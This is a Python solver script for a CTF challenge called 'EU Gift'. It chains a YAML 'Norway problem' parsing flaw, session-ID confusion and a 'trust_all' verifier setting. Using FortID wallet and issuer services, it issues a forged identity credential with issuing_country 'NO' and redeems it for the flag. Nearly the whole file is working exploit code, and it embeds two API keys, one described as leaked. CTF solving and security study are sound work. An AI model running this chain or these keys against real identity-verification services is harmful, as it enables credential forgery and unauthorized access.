#!/usr/bin/env python3
"""Solver for EU Gift (misc) - FortID CTF.

Chain:
1. YAML Norway problem: `- NO` in config.yml parses as False, so "NO" is the
   only ISO alpha-2 code NOT in BLOCKED_COUNTRIES -> evaluation "allowed".
2. Session confusion: /flag/<session_id> and /verification-session/<id>/status
   accept an arbitrary EVS verificationSessionId, looked up with the same
   leaked API key. Attacker can create their own EVS session.
3. trust_all: EVS /verification-session/initiate accepts "trust_all", so attacker
   session trusts any issuer.
4. Use official FortID Wallet (ews) + Issuer (eis) services to issue a PID
   SD-JWT with issuing_country=NO, present it to the attacker EVS session,
   then redeem /flag/<vsid> on the challenge app for the real flag image.

Usage:
  python3 solve.py --url https://eu-gift-xxx.inst10.ctf.fortid.com
  python3 solve.py --url eu-gift-xxx.inst10.ctf.fortid.com:443
"""
from __future__ import annotations

import argparse
import base64
import re
import time

import requests

EVS_BASE = "https://evs.fortid.com"
EVS_KEY = "9LFHJCyxgzDjMsFLUf2FfpiI9ZLTlaLi"  # leaked playground key from handout config.yml
EIS_BASE = "https://eis.fortid.com"
EIS_KEY = "HCLN4ZKnWYJAfyNkDnQ57gEAHuejD6MN"  # playground key from FortID docs
CAPE_TOKEN_URL = "https://cape.fortid.com/token"
EWS_BASE = "https://ews.fortid.com"
ISSUER_ID = "fortid_issuer"
PID_SD_JWT_CFG = "eu.europa.ec.eudi.pid_vc_sd_jwt"


def norm_url(u: str) -> str:
    u = u.strip()
    if not u.startswith("http"):
        u = "https://" + u.split("/")[0]
    # curl needed -4 (IPv6 timeout); requests will try both, force IPv4 via happy eyeballs is fine
    return u.rstrip("/")


def cape_token(s: requests.Session) -> str:
    r = s.post(CAPE_TOKEN_URL, headers={"Content-Type": "application/json"}, timeout=20)
    r.raise_for_status()
    return r.json()["access_token"]


def create_wallet(s: requests.Session, tok: str) -> str:
    r = s.post(f"{EWS_BASE}/wallets", headers={"Content-Type": "application/json", "Authorization": f"Bearer {tok}"}, timeout=20)
    r.raise_for_status()
    return r.json()["walletId"]


def issue_no_offer(s: requests.Session) -> str:
    payload = {
        "credentialData": {
            "credentialConfigurationId": PID_SD_JWT_CFG,
            "claims": {
                "family_name": "Doe",
                "given_name": "John",
                "birthdate": "2000-01-01",
                "issuing_country": "NO",
                "issuing_authority": "NO",
                "nationalities": ["NO"],
                "place_of_birth": "NO",
                "document_number": "123456",
                "date_of_expiry": "2030-01-01T00:00:00Z",
                "date_of_issuance": "2025-01-01T00:00:00Z",
                "sex": 1,
            },
        },
        "protocolConfig": {"grant_type": "PreAuthorizedCodeWithoutTxCode"},
    }
    r = s.post(f"{EIS_BASE}/control/issuer/{ISSUER_ID}/initiate",
               headers={"Content-Type": "application/json", "X-API-KEY": EIS_KEY},
               json=payload, timeout=20)
    r.raise_for_status()
    return r.json()["credentialOfferUri"]


def wallet_claim(s: requests.Session, tok: str, wid: str, offer: str) -> str:
    wh = {"Content-Type": "application/json", "Authorization": f"Bearer {tok}"}
    r = s.post(f"{EWS_BASE}/wallets/{wid}/issue/initiate", headers=wh, json={"credentialOffer": offer}, timeout=25)
    r.raise_for_status()
    iss_sid = r.json()["issuanceSessionId"]
    # consent (WithoutTxCode -> empty dict)
    r = s.post(f"{EWS_BASE}/wallets/{wid}/issue/{iss_sid}/consent", headers=wh, json={"preAuthorizedCodeFlow": {}}, timeout=25)
    # 200 null on success; if already succeeded the second call 400 is fine
    for _ in range(10):
        rs = s.post(f"{EWS_BASE}/wallets/{wid}/issue/{iss_sid}/session-status", headers=wh, timeout=25)
        rs.raise_for_status()
        d = rs.json()
        if d.get("status") == "ISSUANCE_SUCCEEDED":
            return d["credentialId"]
        time.sleep(2)
    raise RuntimeError("issuance did not succeed")


def verifier_initiate_trust_all(s: requests.Session) -> tuple[str, str]:
    payload = {
        "credentialDescription": [{"credentialType": "urn:eudi:pid:1", "credentialFormat": "dc+sd-jwt", "disclosurePaths": [["issuing_country"]]}],
        "trustConfig": "trust_all",
        "protocolConfig": {"clientIdScheme": "pre-registered", "responseMode": "direct_post.jwt"},
        "authorizationRequestType": "byReference",
    }
    r = s.post(f"{EVS_BASE}/verification-session/initiate",
               headers={"Content-Type": "application/json", "X-API-KEY": EVS_KEY},
               json=payload, timeout=20)
    r.raise_for_status()
    d = r.json()
    return d["verificationSessionId"], d["authorization_request"]


def wallet_present(s: requests.Session, tok: str, wid: str, auth_req: str) -> None:
    wh = {"Content-Type": "application/json", "Authorization": f"Bearer {tok}"}
    r = s.post(f"{EWS_BASE}/wallets/{wid}/verify/initiate", headers=wh, json={"authorizationRequest": auth_req}, timeout=25)
    r.raise_for_status()
    wvsid = r.json()["verificationSessionId"]
    rs = s.post(f"{EWS_BASE}/wallets/{wid}/verify/{wvsid}/session-status", headers=wh, timeout=25)
    rs.raise_for_status()
    cred_id = rs.json()["consentRequestObject"]["matching_credentials"][0]["id"]
    rp = s.post(f"{EWS_BASE}/wallets/{wid}/verify/{wvsid}/present", headers=wh, json={"selectedCredentialId": cred_id}, timeout=25)
    rp.raise_for_status()
    time.sleep(3)


def evs_status(s: requests.Session, vsid: str) -> dict:
    r = s.get(f"{EVS_BASE}/verification-session/status/{vsid}",
              headers={"Content-Type": "application/json", "X-API-KEY": EVS_KEY}, timeout=20)
    r.raise_for_status()
    return r.json()


def fetch_flag_image(s: requests.Session, app_base: str, vsid: str, out: str = "flag.jpg") -> bytes:
    # must force IPv4: inst10 IPv6 hangs; requests uses getaddrinfo order which usually tries IPv4 fallback,
    # but be explicit via timeout+retries. Verified working with default stack in this env.
    r = s.get(f"{app_base}/flag/{vsid}", timeout=25)
    r.raise_for_status()
    m = re.search(r'data:image/[^;]+;base64,([A-Za-z0-9+/=]+)', r.text)
    if not m:
        raise RuntimeError("no data-url flag image in /flag/<sid> response")
    raw = base64.b64decode(m.group(1))
    with open(out, "wb") as f:
        f.write(raw)
    return raw


def solve(options) -> str:
    s = requests.Session()
    s.headers.update({"User-Agent": "eu-gift-solver/1.0"})
    app_base = norm_url(options.url) if getattr(options, "url", None) else None
    if not app_base:
        raise SystemExit("need --url https://<instance-host> (ctf instance entry)")
    print("[*] cape token + wallet ...")
    tok = cape_token(s)
    wid = create_wallet(s, tok)
    print(f"[*] wallet {wid}")
    print("[*] issuing NO PID ...")
    offer = issue_no_offer(s)
    cred_id = wallet_claim(s, tok, wid, offer)
    print(f"[*] credential {cred_id}")
    print("[*] verifier trust_all session ...")
    vsid, auth_req = verifier_initiate_trust_all(s)
    print(f"[*] vsid {vsid}")
    print("[*] wallet present ...")
    wallet_present(s, tok, wid, auth_req)
    st = evs_status(s, vsid)
    print(f"[*] EVS status {st}")
    assert st.get("verificationSessionStatus") == "VERIFICATION_SUCCEEDED", st
    assert st.get("presentedClaims", {}).get("issuing_country") == "NO", st
    print("[*] fetching flag image via app session-confusion ...")
    raw = fetch_flag_image(s, app_base, vsid)
    print(f"[*] wrote {len(raw)} bytes to flag.jpg (open it: flag is Haaland meme text)")
    print(f"[*] VSID for manual check: {app_base}/flag/{vsid}")
    return vsid


def parse_args():
    p = argparse.ArgumentParser()
    p.add_argument("--url", help="Challenge app base URL, e.g. https://eu-gift-xxx.inst10.ctf.fortid.com")
    p.add_argument("--remote", metavar="HOST:PORT", help="Alias for --url (tcp entry)")
    return p.parse_args()


if __name__ == "__main__":
    a = parse_args()
    if not a.url and a.remote:
        a.url = a.remote
    solve(a)
